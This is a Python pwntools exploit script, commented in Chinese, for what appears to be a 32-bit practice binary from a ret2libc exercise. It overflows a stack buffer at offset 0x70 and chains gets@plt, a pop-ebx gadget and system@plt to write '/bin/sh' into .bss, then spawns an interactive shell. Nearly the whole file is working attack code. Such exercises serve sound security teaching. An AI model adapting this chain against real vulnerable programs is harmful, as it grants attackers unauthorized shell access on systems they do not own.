#!/usr/bin/env python3
"""ret2libc2：程序里有 system@plt，但 "/bin/sh" 被删了 —— 用 gets 写一个。

目标
    ret/ret2libc2（i386，NX on / no canary / no PIE）

要素
    gets@plt    = 0x08048460
    system@plt  = 0x08048490
    pop ebx;ret = 0x0804843d
    buf2        = 0x0804a080（.bss，可写可读，无须可执行）

利用思路
    一次 ret 只能接一次调用，需把两条调用串起来并维持栈平衡：
        1. gets(buf2)    读入第二行 "/bin/sh"，写入 buf2
        2. pop ebx; ret  把 buf2 弹进 ebx，同时吃掉 gets 的参数槽
        3. system(buf2)  此时栈顶正好是 system 的返回地址槽与参数槽
    布局：[gets@plt][pop ebx;ret][buf2][system@plt][占位返回地址][buf2]
    栈偏移：0x6c + 4 = 0x70。

运行：python src/exp_rop/ret2libc2.py
"""

from pathlib import Path

from pwn import context, flat, process

ROOT = Path(__file__).resolve().parents[2]
BIN = ROOT / "ret" / "ret2libc2"

OFFSET = 0x70

GETS_PLT = 0x08048460
SYSTEM_PLT = 0x08048490
POP_EBX_RET = 0x0804843D
BUF2 = 0x0804A080
RET_PLACEHOLDER = 0xDEADBEEF

BANNER = b"What do you think ?"

context.arch = "i386"
context.log_level = "info"


def payload() -> bytes:
    return flat(
        b"A" * OFFSET,
        GETS_PLT, POP_EBX_RET, BUF2,          # gets(buf2)
        SYSTEM_PLT, RET_PLACEHOLDER, BUF2,    # system(buf2)
    )


def main() -> None:
    p = process(str(BIN))
    p.recvuntil(BANNER)
    p.sendline(payload())
    p.sendline(b"/bin/sh")        # 供链上第二次 gets 读取
    p.interactive()


if __name__ == "__main__":
    main()
